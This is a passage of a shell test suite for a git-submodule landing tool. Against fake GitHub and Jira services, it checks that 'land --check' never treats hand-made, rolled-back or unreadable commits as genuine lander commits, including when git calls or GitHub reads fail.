# 4. A pointer to the merge commit of a PR merged into a side branch, not the member's base (invariant 3).
git --git-dir "$R/app.git" branch side development; ctl issue XX-18 Task "Off base"
push_change app feature/XX-18-off-base e.txt e side >/dev/null; ctl pr acme/app 72 feature/XX-18-off-base side; M72=$(ctl merge acme/app 72)
d="$LAB/e"; rm -rf "$d"; git clone -q "$R/parent.git" "$d"; git -C "$d" update-index --cacheinfo "160000,$M72,app"
git -C "$d" commit -qm "XX-18: land app"; git -C "$d" push -q origin HEAD:refs/heads/feature/XX-18-off-base; rm -rf "$d"
is "finding 4: a pointer to a PR merged into a side branch, not app's base: not a lander commit" \
  "$(rpo "$MAIN" land --check --commit "$(tip parent feature/XX-18-off-base)" | tail -1)" "check=not-lander: app#72 merged into side, not app's base"
# The root's own PR merged before its members' pointers landed: stopped, and the lander never goes onto the base.
mkset XX-19 "Root first" 73; B19=feature/XX-19-root-first
push_change parent "$B19" own.txt own >/dev/null; ctl pr acme/parent 74 "$B19" development; ctl merge acme/parent 74 >/dev/null
DEV=$(tip parent development); ctl merge acme/app 73 >/dev/null
is "the root's PR merged before its members' pointers: stopped half-merged; the lander lands nothing, the base untouched" \
  "$(nx XX-19 state code) $(field "$(lab XX-19)" result) $(tip parent development)" "stopped half-merged nothing $DEV"
# JSW-98: the review under a lander chain, on the root's own work (JSW-88's own landing, jira-sdlc#85), read with its
# creator: GitHub's combined status carries none, and the fake's doesn't either, so the old read failed this.
mkset XX-21 "Own work too" 75; B21=feature/XX-21-own-work-too
O21=$(push_change parent "$B21" XX-21-own.txt own); ctl pr acme/parent 76 "$B21" development
ctl status "$O21" jsw/review success "v1 approved · reviewer · run app:503"; ctl merge acme/app 75 >/dev/null
is "JSW-98: the root's own work approved, the lander on top of it: merging, the user's" \
  "$(field "$(lab XX-21)" result) $(nx XX-21) $(rpo "$MAIN" next XX-21 --role reviewer | awk -F'\t' '$1 == "." { print $7 }')" \
  "landed merging merge user success"
is "  …the lander chain covers that work, which isn't on the base: its review is read, not taken as the base's" \
  "$(git --git-dir "$R/parent.git" rev-parse "$(tip parent "$B21")^1") $(git --git-dir "$R/parent.git" merge-base --is-ancestor "$O21" development && echo on-base || echo off-base)" \
  "$O21 off-base"
is "  …land --check on that lander commit: the bot's jsw/land, landed" "$(field "$(rpo "$MAIN" land --check --commit "$(tip parent "$B21")")" record)" landed
ctl status "$O21" jsw/review success "v1 approved · reviewer · run app:503" other-account
is "  …a look-alike (another account's approval) under it instead: stopped, record-invalid" "$(nx XX-21 state action who code)" "stopped decide user record-invalid"

# 3. A story with members lands: its member PR merged, its pointers go on the story's landing PR, which merges last.
mkworld wsl app
ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
push_change app feature/XX-41-the-first README.md first >/dev/null
ctl pr acme/app 12 feature/XX-41-the-first "$SB"; ctl status "$(tip app feature/XX-41-the-first)" jsw/review success "v1 approved · reviewer · run app:1"
ctl merge acme/app 12 >/dev/null; land_merge XX-41
for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/qa success "v1 passed · round 1 · run app:2"; done
ctl pr acme/app 20 "$SB" development; ctl pr acme/parent 30 "$SB" development
for r in parent app; do ctl status "$(tip "$r" "$SB")" jsw/review success "v1 approved · reviewer · run app:3"; done
is "finding 3: a story with members, approved: merge app#20, land, then parent#30" "$(nx XX-40 state action)" "approved merge"
M20=$(ctl merge acme/app 20)
is "  …its member PR merged: landing (not refresh)" "$(nx XX-40)" "landing land script"
out=$(rp "$MAIN" advance XX-40 --role reviewer)
is "  …advance lands it on the story's landing PR: merging" "$(printf '%s\n' "$out" | grep -c '^did=land XX-40') $(nx XX-40) $(git --git-dir "$R/parent.git" ls-tree "$(tip parent "$SB")" app | awk '{ print $3 }')" \
  "1 merging merge user $M20"
ctl merge acme/parent 30 >/dev/null
is "  …the landing PR merged: the story is merged" "$(nx XX-40 state)" merged

# Done in Jira before the landing (JSW-99): a merge automation moves the issue to Done as its member PR merges. D12
# is nothing merged, so the lander still runs, and the landing ends merged with no notice. Its own world: its landing
# moves development's pointer, which the cases above pin.
mkworld wd app
mkset XX-30 "Done early" 68; B30=feature/XX-30-done-early
M68=$(ctl merge acme/app 68); ctl jstatus XX-30 Done
is "Done in Jira, the member PR merged, the pointer not landed: landing, the lander's (not done-not-merged)" \
  "$(nx XX-30 state action who code)" "landing land script -"
is "  …its reason says Jira moved early" "$(field "$(rpo "$MAIN" next XX-30 --role reviewer)" reason)" \
  "every member PR merged (app): the workspace's pointers to land (repos.sh land XX-30) (Jira moved it to Done before the landing)"
is "  …repos.sh land lands it: the pointer its PR's merge commit" \
  "$(field "$(lab XX-30)" result) $(git --git-dir "$R/parent.git" ls-tree "$(tip parent "$B30")" app | awk '{ print $3 }')" "landed $M68"
ctl merge acme/parent "$(landpr XX-30)" >/dev/null
is "  …the landing PR merged: merged, no ready-for-Done notice (it's Done already)" "$(nx XX-30 state notice)" "merged -"

# JSW-102: GitHub fills its commit-to-PR index (commits/<sha>/pulls) asynchronously: [] for a minute or more after a
# merge. The landing queue merges and lands within seconds, so land --check must not read a genuine lander commit as
# not-lander on that empty answer (JSW-101's landing failed so). Its own world: the cases above pin development.
mkworld wi app
mkset XX-50 "Fresh merge" 90; B50=feature/XX-50-fresh-merge
ctl set acme/app index_lag 1
M90=$(ctl merge acme/app 90)
is "JSW-102: the lander lands right after the member PR's merge" "$(field "$(lab XX-50)" result)" landed
L50=$(tip parent "$B50"); reads
is "  …the index has no PR for its merge commit yet: land --check reads the PR the commit names, by number: lander" \
  "$(rpo "$MAIN" land --check --commit "$L50" | tail -1)" "check=lander: 1 lander commit(s) of XX-50"
is "  …one read of app#90 by number, none of the index" "$(count 'gh acme/app pull$') $(count 'gh acme/app pulls')" "1 0"
H50=$(hand "XX-50: land app" app "$M90")
contract_run repos-land check-unknown rpc "$MAIN" land --check --commit "$H50"
ctl set acme/app index_lag ""
is "  …a commit naming no PR reads unknown while the index is empty, then lander once it fills" \
  "$(rpo "$MAIN" land --check --commit "$H50" | tail -1)" "check=lander: 1 lander commit(s) of XX-50"
ctl set acme/app index_lag 1
D50=$(push_change app development direct.txt d)   # straight onto app's base: no PR merged as it
H51=$(hand "$(printf 'XX-50: land app\n\n- app: %s → %s (app#90, merged)' "${M90:0:12}" "${D50:0:12}")" app "$D50")
is "  …a commit naming a PR that merged as another commit: not a lander commit (the PR's own record, a complete read)" \
  "$(rpo "$MAIN" land --check --commit "$H51" | tail -1)" "check=not-lander: app ${D50:0:12} is no PR's merge commit: app#90 merged as ${M90:0:12}"
D51=$(push_change app development direct2.txt e)
ctl pr acme/app 91 feature/XX-50-fresh-merge development; ctl close acme/app 91
H52=$(hand "$(printf 'XX-50: land app\n\n- app: %s → %s (app#91, merged)' "${D50:0:12}" "${D51:0:12}")" app "$D51")
is "  …a commit naming a PR that was closed unmerged: not a lander commit" \
  "$(rpo "$MAIN" land --check --commit "$H52" | tail -1)" "check=not-lander: app#91 isn't merged"
ctl set acme/app index_lag ""
# A 200 answer with no PR in it, or half of one, is an incomplete read: unknown, never not-lander (JSW-102 review 472,
# its test).
cp "$BIN/gh" "$LAB/gh.real"
for part in '{}' '{"number":90,"merged_at":"2026-12-02T00:00:00Z","merge_commit_sha":null,"head":{"ref":"feature/XX-50-fresh-merge"},"base":{"ref":"development"}}'; do
  printf '#!/bin/sh\ncase "$*" in "api repos/acme/app/pulls/90") echo %s; exit 0;; esac\nexec python3 %s gh "$@"\n' "'$part'" "$FAKES" > "$BIN/gh"
  is "  …pulls/90 answering ${part:0:20}: unknown, never not-lander" \
    "$(rpo "$MAIN" land --check --commit "$L50" | tail -1 | cut -d: -f1)" "check=unknown"
done
cp "$LAB/gh.real" "$BIN/gh"
# A member's fetch that fails is an incomplete read too (JSW-102 revision 1): land --check can't tell whether a pointer
# is on its member's base, or contains the one before it, from refs and objects it couldn't bring up to date.
D53=$(push_change app development direct3.txt f)   # on app's origin, never fetched into the checkout
H53=$(hand "$(printf 'XX-50: land app\n\n- app: %s → %s (app#90, merged)' "${D51:0:12}" "${D53:0:12}")" app "$D53")
mv "$R/app.git" "$R/app.away"   # app's origin unreachable: every fetch in the member fails (its URL, and so its slug, intact)
git -C "$MAIN/app" update-ref refs/remotes/origin/development "$M90^1"   # as last fetched before app#90 merged
is "  …app's fetch failing, its origin/development from before the merge: unknown, never not-lander" \
  "$(rpo "$MAIN" land --check --commit "$L50" | tail -1 | cut -d: -f1)" "check=unknown"
is "  …a pointer whose commit the checkout can't fetch: unknown (whether it moves forward can't be read)" \
  "$(rpo "$MAIN" land --check --commit "$H53" | tail -1 | cut -d: -f1)" "check=unknown"
mv "$R/app.away" "$R/app.git"
is "  …fetched again: a verdict (app#90 merged as another commit)" "$(rpo "$MAIN" land --check --commit "$H53" | tail -1)" \
  "check=not-lander: app ${D53:0:12} is no PR's merge commit: app#90 merged as ${M90:0:12}"
# A commit still missing after a fetch that worked (git's 128) is never "contains" (JSW-102 review 474): only a proven
# ancestry is. Its test: a pointer moved from a commit app's origin doesn't have.
wicommit() { # wicommit <parent> <app-sha> <message> [<parent2>] — a root commit on <parent> moving app, pushed to its own branch
  local i="$LAB/t.idx" c; rm -f "$i"
  GIT_INDEX_FILE="$i" git -C "$MAIN" read-tree "${4:-$1}"; GIT_INDEX_FILE="$i" git -C "$MAIN" update-index --cacheinfo "160000,$2,app"
  c=$(git -C "$MAIN" commit-tree "$(GIT_INDEX_FILE="$i" git -C "$MAIN" write-tree)" -p "$1" ${4:+-p "$4"} -m "$3")
  git -C "$MAIN" -c push.recurseSubmodules=no push -q origin "$c:refs/heads/t-${c:0:12}"; echo "$c"; }
git -C "$MAIN" fetch -q origin
GONE=1111111111111111111111111111111111111111
APPROVED=$(wicommit "$(tip parent development)" "$GONE" "work that records a member commit nobody pushed")
H60=$(wicommit "$APPROVED" "$M90" "$(printf 'XX-50: land app\n\n- app: %s → %s (app#90, merged)' "${GONE:0:12}" "${M90:0:12}")")
is "  …a pointer moved from a commit app's origin doesn't have: not a lander commit" \
  "$(rpo "$MAIN" land --check --commit "$H60" | tail -1 | cut -d: -f1)" "check=not-lander"
# The other caller, the same hole: merging the base in, no pointer may stay behind the base's. The base records a member
# commit app's origin doesn't have; the re-land keeps a real PR's merge commit: that can't be shown to contain it.
mkset XX-51 "Second" 92; M92=$(ctl merge acme/app 92); git -C "$MAIN/app" fetch -q origin
git -C "$MAIN" fetch -q origin; DEV=$(tip parent development)
P1=$(wicommit "$DEV" "$(git -C "$MAIN" ls-tree "$DEV" app | awk '{ print $3 }')" "plain work, no lander's")   # ends the chain
P2=$(wicommit "$P1" "$GONE" "the base records a member commit nobody pushed")
git --git-dir "$R/parent.git" update-ref refs/heads/development "$P2"   # on origin/development: a second parent may be
H61=$(wicommit "$P1" "$M92" "$(printf 'XX-51: land app\n\n- app: %s → %s (app#92, merged)' "$(git -C "$MAIN" ls-tree "$P1" app | awk '{ print substr($3, 1, 12) }')" "${M92:0:12}")" "$P2")
is "  …a re-land keeping a pointer that can't be shown to contain the base's: not a lander commit" \
  "$(rpo "$MAIN" land --check --commit "$H61" | tail -1 | sed 's/[0-9a-f]\{12\}/<sha>/g')" \
  "check=not-lander: it leaves app at <sha>, behind its second parent's <sha>: a lander commit never moves a pointer back"
git --git-dir "$R/parent.git" update-ref refs/heads/development "$DEV"

# --- the second review (JSW-88, reviewer run 447) ---------------------------------------------------------------------
# (relander: with the helpers, above)
# C. A hand merge titled like the lander's, keeping the branch's old pointer: it would roll back another landing.
mkworld wr app server
mkset XX-9 "Mine" 61; B9=feature/XX-9-mine
ctl issue XX-12 Task "Theirs"; git --git-dir "$R/parent.git" branch -f feature/XX-12-theirs development
push_change server feature/XX-12-theirs s.txt theirs >/dev/null; ctl pr acme/server 7 feature/XX-12-theirs development
ctl status "$(tip server feature/XX-12-theirs)" jsw/review success "v1 approved · reviewer · run app:502"
ctl merge acme/app 61 >/dev/null; lab XX-9 >/dev/null
ctl merge acme/server 7 >/dev/null; land_merge XX-12      # XX-12 moved server on development
LT9=$(tip parent "$B9")   # the lander's commit
RB=$(relander "$B9" "XX-9: land server" server ours)
is "C: a hand merge titled like the lander's keeping an old pointer: not a lander commit" \
  "$(rpo "$MAIN" land --check --commit "$RB" | tail -1 | sed 's/[0-9a-f]\{12\}/<sha>/g')" \
  "check=not-lander: it leaves server at <sha>, behind its second parent's <sha>: a lander commit never moves a pointer back"
is "  …so it covers nothing: the landing PR isn't merging" "$(nx XX-9 state)" stopped
git --git-dir "$R/parent.git" update-ref "refs/heads/$B9" "$LT9"
RL=$(relander "$B9" "XX-9: land server" server containing)
is "  …the same merge with the pointer that contains both (the lander's own): a lander commit" \
  "$(rpo "$MAIN" land --check --commit "$RL" | tail -1)" "check=lander: 2 lander commit(s) of XX-9"
# The rule's PR base, for a story's feature: its member PR merged into the story's branch, not the member's own base.
ctl issue XX-20 Task "Off the story"; git --git-dir "$R/parent.git" branch feature/XX-20-off-the-story development
push_change app feature/XX-20-off-the-story f.txt f >/dev/null; ctl pr acme/app 80 feature/XX-20-off-the-story development
M80=$(ctl merge acme/app 80)
d="$LAB/os"; rm -rf "$d"; git clone -q "$R/parent.git" "$d"; git -C "$d" checkout -q feature/XX-20-off-the-story
git -C "$d" update-index --cacheinfo "160000,$M80,app"; git -C "$d" commit -qm "XX-20: land app"; git -C "$d" push -q origin HEAD; rm -rf "$d"
is "  …a story feature's pointer to a PR merged into the member's own base, not the story's branch: not a lander commit" \
  "$(rpo "$MAIN" land --check --commit "$(tip parent feature/XX-20-off-the-story)" --base feature/XX-99-the-story | tail -1)" \
  "check=not-lander: app#80 merged into development, not the story's branch feature/XX-99-the-story"
# B (second part). On a story's branch the lander's own re-land is no foreign commit. Another landing moved app's
# pointer on development before the story's member PR merged; the lander then merges development in and sets app to
# the story PR's merge commit, which contains both sides (the reviewer's S5). Built here as the lander builds it: the
# story reads refresh in that state until refresh exists (JSW-89), so the lander itself doesn't run yet.
mkworld wsf app
ctl issue XX-40 Story "The story"; ctl issue XX-41 Subtask "The first" XX-40; SB=feature/XX-40-the-story
rp "$MAIN" cut XX-40 --role assigner --add app >/dev/null; rp "$MAIN" advance XX-40 --role assigner >/dev/null
push_change app feature/XX-41-the-first README.md first >/dev/null
ctl pr acme/app 12 feature/XX-41-the-first "$SB"; ctl status "$(tip app feature/XX-41-the-first)" jsw/review success "v1 approved · reviewer · run app:1"
ctl merge acme/app 12 >/dev/null; land_merge XX-41
OTHER=$(push_change app development other.txt "another issue's app work"); pointer development app "$OTHER"
ctl pr acme/app 20 "$SB" development; M20=$(ctl merge acme/app 20)
STORY_TIP=$(tip parent "$SB")
RL=$(relander "$SB" "XX-40: land app" app "$M20")
is "B: a story branch carrying the lander's re-land commit: no foreign-commit" "$(nx XX-40 code)" "-"
git --git-dir "$R/parent.git" update-ref "refs/heads/$SB" "$STORY_TIP"
RB=$(relander "$SB" "XX-40: land app" app ours)
is "  …a merge titled like the lander's keeping app's old pointer: foreign-commit" "$(nx XX-40 code)" foreign-commit

# --- JSW-104: a pointer move git is told to hide ----------------------------------------------------------------------
# land --check reads the pointers a commit moves through git diff, so a project hiding them (ignoring, above) must not
# turn a hand-made `<KEY>: land` commit into a lander commit (JSW-102's invariant).
echo "JSW-104: land --check with git told to hide member pointer moves ($HIDES)"
# A hand-made two-parent `<KEY>: land` commit (the re-land's shape: the base merged in) that moves app to a commit
# pushed straight onto app's base, naming a PR that merged as another commit. The pointer moved is all it changes.
use wi; git -C "$MAIN" fetch -q origin; DEV=$(tip parent development); DEVAPP=$(git -C "$MAIN" ls-tree "$DEV" app | awk '{ print $3 }')
D54=$(push_change app development direct4.txt g)   # contains DEV's app pointer: a forward move, on app's base
W1=$(wicommit "$DEV" "$DEVAPP" "plain work, no lander's")
H54=$(wicommit "$W1" "$D54" "$(printf 'XX-50: land app\n\n- app: %s → %s (app#90, merged)' "${DEVAPP:0:12}" "${D54:0:12}")" "$DEV")
WANT="check=not-lander: app ${D54:0:12} is no PR's merge commit: app#90 merged as ${M90:0:12}"
is "JSW-104: a hand-made two-parent land commit moving a pointer no PR merged as: not a lander commit" \
  "$(rpo "$MAIN" land --check --commit "$H54" | tail -1)" "$WANT"
for how in $HIDES; do
  is "  …$how hiding the move: still not a lander commit, never lander" "$(ignoring "$how" rpo "$MAIN" land --check --commit "$H54" | tail -1)" "$WANT"
done
# The same settings change no genuine lander commit's reading: one parent (XX-50's, wi), two members (XX-9's, wl), the
# base merged in (XX-11's re-land, wl; XX-9's, wr). The whole answer, each read with the option and without.
same_reading() { # same_reading <label> <commit> — land --check reads <commit> lander, and the same with each option
  local plain; plain=$(rpo "$MAIN" land --check --commit "$2")
  is "  …$1, read plainly: lander" "$(printf '%s\n' "$plain" | tail -1 | cut -d: -f1)" "check=lander"
  for how in $HIDES; do is "  …$1, $how on: the same reading" "$(ignoring "$how" rpo "$MAIN" land --check --commit "$2")" "$plain"; done; }
same_reading "XX-50's lander commit (one parent)" "$L50"
use wl; same_reading "XX-9's lander commit (two members)" "$LC"; same_reading "XX-11's re-land (two parents)" "$R11"
use wr; same_reading "XX-9's re-land keeping the containing pointer (two parents)" "$(tip parent feature/XX-9-mine)"

# One parent, two members, one of them hidden (submodule.server.ignore=all only): the hidden move is still checked.
# mkc <parent> <parent2|-> <message> <member=sha | +file>… — a root commit on <parent> (the tree <parent2>'s when given),
# moving each member to its sha and adding each file, pushed to its own branch.
mkc() { local p="$1" p2="$2" msg="$3" i="$LAB/t.idx" c e; shift 3; [ "$p2" = - ] && p2=""; rm -f "$i"
  GIT_INDEX_FILE="$i" git -C "$MAIN" read-tree "${p2:-$p}"
  for e; do case "$e" in
    +*) GIT_INDEX_FILE="$i" git -C "$MAIN" update-index --add --cacheinfo "100644,$(echo x | git -C "$MAIN" hash-object -w --stdin),${e#+}" ;;
    *)  GIT_INDEX_FILE="$i" git -C "$MAIN" update-index --cacheinfo "160000,${e#*=},${e%%=*}" ;;
  esac; done
  c=$(git -C "$MAIN" commit-tree "$(GIT_INDEX_FILE="$i" git -C "$MAIN" write-tree)" -p "$p" ${p2:+-p "$p2"} -m "$msg")
  git -C "$MAIN" -c push.recurseSubmodules=no push -q origin "$c:refs/heads/t-${c:0:12}"; echo "$c"; }
use wl; git -C "$MAIN" fetch -q origin
LC1=$(git -C "$MAIN" rev-parse "$LC^1"); A0=$(git -C "$MAIN" ls-tree "$LC1" app | awk '{ print $3 }'); S0=$(git -C "$MAIN" ls-tree "$LC1" server | awk '{ print $3 }')
A61=$(git -C "$MAIN" ls-tree "$LC" app | awk '{ print $3 }'); S62=$(git -C "$MAIN" ls-tree "$LC" server | awk '{ print $3 }')
SU=$(push_change server feature/XX-9-unmerged u.txt u)   # off server's base: forward from S0, merged by no PR
H9=$(mkc "$LC1" - "$(printf 'XX-9: land app server\n\n- app: %s → %s (app#61, merged)\n- server: %s → %s (server#62, merged)' \
  "${A0:0:12}" "${A61:0:12}" "${S0:0:12}" "${SU:0:12}")" "app=$A61" "server=$SU")
WANT9="check=not-lander: server ${SU:0:12} is no PR's merge commit: server#62 merged as ${S62:0:12}"
for how in module gitmodules; do
  is "  …one parent, app's genuine move and server's hidden ($how, server only): not a lander commit" \
    "$(IGNORE_MEMBERS=server ignoring "$how" rpo "$MAIN" land --check --commit "$H9" | tail -1)" "$WANT9"
done

# A git read that fails prints nothing; its exit status, not its empty output, is the answer (JSW-104 revision 1,
# review run 487). Each case reads `unknown` (exit 4), never a verdict: a broken config, then each git call failing.
# configured <key> <value> <cmd…> — <cmd> with <key> set in the root's config.
configured() { local k="$1" v="$2" rc; shift 2; git -C "$MAIN" config "$k" "$v"; "$@"; rc=$?; git -C "$MAIN" config --unset "$k"; return "$rc"; }
chk() { rpo "$MAIN" land --check --commit "$1" | tail -1; }
use wi; git -C "$MAIN" fetch -q origin
H55=$(mkc "$W1" "$DEV" "XX-50: land app" +evil.sh)   # the re-land's shape, carrying a file nobody reviewed
is "JSW-104 r1: a two-parent land commit adding a file: not a lander commit" "$(chk "$H55")" "check=not-lander: it changes evil.sh, which isn't a member pointer"
for c in "$H54" "$H55"; do
  is "  …${c:0:7}: diff.orderFile naming a missing file (git diff exits 128): unknown, never lander" \
    "$(configured diff.orderFile no-such-orderfile chk "$c" | sed 's/: .*//')" "check=unknown"
done
for kv in diff.algorithm=bogus diff.context=bogus diff.renames=bogus; do
  is "  …$kv (git log, git diff fail): unknown, never not-lander on a read that failed" \
    "$(configured "${kv%%=*}" "${kv#*=}" chk "$H54" | sed 's/: .*//')" "check=unknown"
done
is "  …git merge-base failing on whether the pointer is on app's origin/development: unknown" \
  "$(failing "*merge-base --is-ancestor $M90 refs/remotes/origin/development*" chk "$L50" | sed 's/: .*//')" "check=unknown"
ORPHAN=$(git -C "$MAIN" commit-tree "$(git -C "$MAIN" rev-parse "$DEV^{tree}")" -m "no history")
H56=$(mkc "$ORPHAN" "$DEV" "XX-50: land app")
is "  …two parents that share no history: a complete no (git merge-tree can't merge them)" "$(chk "$H56")" \
  "check=not-lander: its two parents share no history: git merge-tree can't merge them"
use wl
is "  …git merge-base failing on whether the chain's first commit is on the base (covers=): unknown" \
  "$(failing "*merge-base --is-ancestor $LC1 refs/remotes/origin/development*" chk "$LC" | sed 's/: .*//')" "check=unknown"
use wr; RLW=$(tip parent feature/XX-9-mine); RP2=$(git --git-dir "$R/parent.git" rev-parse "$RLW^2")
for g in "* rev-list --parents *" "*merge-base --is-ancestor $RP2 refs/remotes/origin/development*" "* merge-tree *" "* ls-tree $RP2 *"; do
  is "  …XX-9's re-land, git failing on '${g//\*/}': unknown" "$(failing "$g" chk "$RLW" | sed 's/: .*//')" "check=unknown"
done
# The ls-tree of the second parent guards a rollback: failing, it read as "no pointer there" and passed a hand merge
# keeping server's old pointer as a lander commit.
git --git-dir "$R/parent.git" update-ref refs/heads/feature/XX-9-mine "$LT9"   # on XX-9's own lander commit, as C above
RBW=$(relander feature/XX-9-mine "XX-9: land server" server ours); git --git-dir "$R/parent.git" update-ref refs/heads/feature/XX-9-mine "$RLW"
is "  …that hand merge, read plainly: not a lander commit" "$(chk "$RBW" | sed 's/[0-9a-f]\{12\}/<sha>/g')" \
  "check=not-lander: it leaves server at <sha>, behind its second parent's <sha>: a lander commit never moves a pointer back"
RBP2=$(git --git-dir "$R/parent.git" rev-parse "$RBW^2")
is "  …a hand merge keeping server's old pointer, git ls-tree failing on its second parent: unknown, never lander" \
  "$(failing "* ls-tree $RBP2 *" chk "$RBW" | sed 's/: .*//')" "check=unknown"

# JSW-104 revision 2 (re-review run 491): the reads the last round missed, then every git call swept.
# 1. The member list (.gitmodules' paths): failing, it was empty, and the rollback guard ran over no member.
#    A two-parent land commit over a first parent that moved app sideways: app stays behind the base's.
#    The first parent moves app sideways (to a commit that doesn't contain the base's), the base doesn't touch app: the
#    parents merge clean, the commit's tree is that merge, and only the rollback guard says no. With the member list
#    empty it ran over nothing: lander (the sweep below fails that one read on its own).
use wi; git -C "$MAIN" fetch -q origin
git --git-dir "$R/app.git" branch -f before-dev "$DEVAPP^"
SIDE=$(push_change app feature/XX-50-sideways s.txt s before-dev)   # doesn't contain DEV's app pointer
P1S=$(mkc "$DEV" - "app moved sideways" "app=$SIDE"); P2S=$(mkc "$DEV" - "later work on development" +later.txt)
git --git-dir "$R/parent.git" update-ref refs/heads/development "$P2S"
HS=$(git -C "$MAIN" commit-tree "$(git -C "$MAIN" merge-tree --write-tree --no-messages "$P1S" "$P2S" | head -1)" -p "$P1S" -p "$P2S" -m "XX-50: land app")
git -C "$MAIN" -c push.recurseSubmodules=no push -q origin "$HS:refs/heads/t-${HS:0:12}"
is "JSW-104 r2: a land commit leaving app behind the base it merges in: not a lander commit" "$(chk "$HS")" \
  "check=not-lander: it leaves app at ${SIDE:0:12}, behind its second parent's ${DEVAPP:0:12}: a lander commit never moves a pointer back"
GM="* config -f *.gitmodules --get-regexp *"   # every read of .gitmodules' paths
is "  …every read of the member list failing: unknown, never lander" "$(failing "$GM" chk "$HS" | sed 's/: .*//')" "check=unknown"
# The sweep (below) fails each git call land --check makes on a commit, one at a time: whatever it reads, a failed read
# is never `lander`, and on a genuine lander commit never `not-lander` either (only unknown, exit 4, or a refusal to
# run). A git call added later without its exit checked fails it. Its commits: three genuine lander commits in the main
# checkout (one parent; two members; a two-parent re-land, a chain of two), one more in a stale checkout (below: the
# fetch-then-look-again path), and five hand-made ones.
# sweep <label> <lander|no> <commit> — what land --check reads plainly (lander, or no: anything but lander), then the
# same with each of its git calls failing in turn. In $MAIN, read once first so what it fetches is there; with
# SWEEP_FRESH=<pristine copy> SWEEP_DIR=<checkout>, every run starts from that copy instead (nothing fetched yet).
sweep() { local label="$1" want="$2" c="$3" d="$LAB/sweep" dir="${SWEEP_DIR:-$MAIN}" n i out ans rc bad="" hit=0
  rm -rf "$d"; mkdir -p "$d"; export FAKE_GIT_DIR="$d" FAKE_GIT_NTH=0
  fresh() { [ -z "${SWEEP_FRESH:-}" ] || { rm -rf "$dir"; cp -a "$SWEEP_FRESH" "$dir"; }; }
  [ -n "${SWEEP_FRESH:-}" ] || rpo "$dir" land --check --commit "$c" >/dev/null   # once to fetch what it needs
  fresh; rm -f "$d/n" "$d/trace"; out=$(rpo "$dir" land --check --commit "$c"); cp "$d/trace" "$d/plain-trace" 2>/dev/null
  # no git call counted (no counter, or one holding no number: a checkout that broke first) sweeps nothing: it fails
  { n=$(sw_count "$d/n") && [ "$n" -gt 0 ]; } || { n=0; bad="the healthy run counted no git call
"; }
  ans=$(printf '%s\n' "$out" | sed -n 's/^\(check=[a-z-]*\).*/\1/p' | tail -1)
  case "$want" in lander) is "sweep: $label, read plainly: lander" "$ans" check=lander ;;
                  *)      is "sweep: $label, read plainly: not lander" "$( [ "$ans" != check=lander ] && echo yes)" yes ;; esac
  i=1
  while [ "$i" -le "$n" ]; do
    fresh; rm -f "$d/n" "$d/failed"; FAKE_GIT_NTH=$i
    out=$(rpo "$dir" land --check --commit "$c"; echo "exit=$?"); rc=${out##*exit=}
    if [ -f "$d/failed" ]; then
      hit=$((hit + 1)); ans=$(printf '%s\n' "$out" | sed -n 's/^\(check=[a-z-]*\).*/\1/p' | tail -1)
      # gh.sh's project root (_jst_config): its lookup failing falls back to $PWD, here the same project, and only
      # chooses the token GitHub is read with, never what GitHub answers. A genuine commit stays lander; never a
      # hand-made one.
      case "$want:$ans:$(cut -d' ' -f2- "$d/failed")" in
        "lander:check=lander:rev-parse --show-toplevel"|"lander:check=lander:-C "*" rev-parse --show-superproject-working-tree") ans=check=unknown rc=4 ;;
      esac
      case "$want:$ans:$rc" in
        *:check=lander:*) bad="$bad$(cut -c1-150 "$d/failed") → lander
" ;;
        lander:check=unknown:4|lander::2|lander::4) ;;
        lander:*) bad="$bad$(cut -c1-150 "$d/failed") → ${ans:-no answer} (exit $rc)
" ;;
      esac
    fi
    i=$((i + 1))
  done
  unset FAKE_GIT_NTH FAKE_GIT_DIR
  is "sweep: $label: each of its $hit git calls failing in turn: never lander$( [ "$want" = lander ] && echo ', never not-lander')" "$bad" ""; }
sweep "a land commit leaving app behind the base's (two parents)" no "$HS"
git --git-dir "$R/parent.git" update-ref refs/heads/development "$DEV"; git -C "$MAIN" fetch -q origin
sweep "XX-50's lander commit (one parent, its PR named)" lander "$L50"
sweep "a two-parent land commit moving app to a commit no PR merged as" no "$H54"
sweep "a two-parent land commit adding a file" no "$H55"
use wl
# 2. covers=: whether origin/<base> exists, read with its failure taken for "no such ref".
is "  …covers=: git rev-parse failing on origin/development: unknown, never covers=<sha>" \
  "$(failing "* rev-parse -q --verify refs/remotes/origin/development *" chk "$LC" | sed 's/: .*//')" "check=unknown"
# 3. land_shape_contains: merge-base failing with both commits here (and so after the fetch too) was "doesn't contain".
is "  …whether app's new pointer contains its old one: git merge-base failing twice: unknown, never not-lander" \
  "$(failing "*merge-base --is-ancestor $A0 $A61*" chk "$LC" | sed 's/: .*//')" "check=unknown"
sweep "XX-9's lander commit (two members)" lander "$LC"
sweep "one parent, two members, server moved to a commit no PR merged as" no "$H9"
use wr
is "  …the member list failing on a genuine re-land: unknown" "$(failing "$GM" chk "$RLW" | sed 's/: .*//')" "check=unknown"
sweep "XX-9's re-land over its lander commit (two parents, a chain of two)" lander "$RLW"
git --git-dir "$R/parent.git" update-ref refs/heads/feature/XX-9-mine "$RBW"
sweep "a hand merge keeping server's old pointer (two parents)" no "$RBW"
git --git-dir "$R/parent.git" update-ref refs/heads/feature/XX-9-mine "$RLW"

# JSW-104 revision 3 (re-review run 494).
# 1. land --check's unknown says why: land_repos's reason, once lost in the $(…) it ran in.
use wl
is "JSW-104 r3: land --check's unknown says why: the member list can't be read" "$(failing "$GM" chk "$LC")" \
  "check=unknown: .gitmodules can't be read: fatal: injected: read again"
git -C "$MAIN" submodule deinit -q -f server
is "JSW-104 r3: …a member isn't checked out here" "$(chk "$LC")" \
  "check=unknown: server isn't checked out here, so its commits can't be read: read again"
git -C "$MAIN" submodule update -q --init server
# 2. The fetch-then-look-again path: a checkout cloned before the member PR merged, its root's fetch not recursing into
# the members, so land --check must fetch app's merge commit before it can read it. Each run of the sweep starts from
# that checkout as cloned.
# development's tip in this world is a hand-made `XX-50: land app` commit (above), which a chain over it would reach and
# rightly refuse: XX-52 is built on a plain commit instead.
use wi; ST="$W/stale"; ST0="$W/stale0"; rm -rf "$ST" "$ST0"
git --git-dir "$R/parent.git" update-ref refs/heads/development "$W1"
git clone -q git@github.com:acme/parent.git "$ST"; git -C "$ST" submodule update -q --init
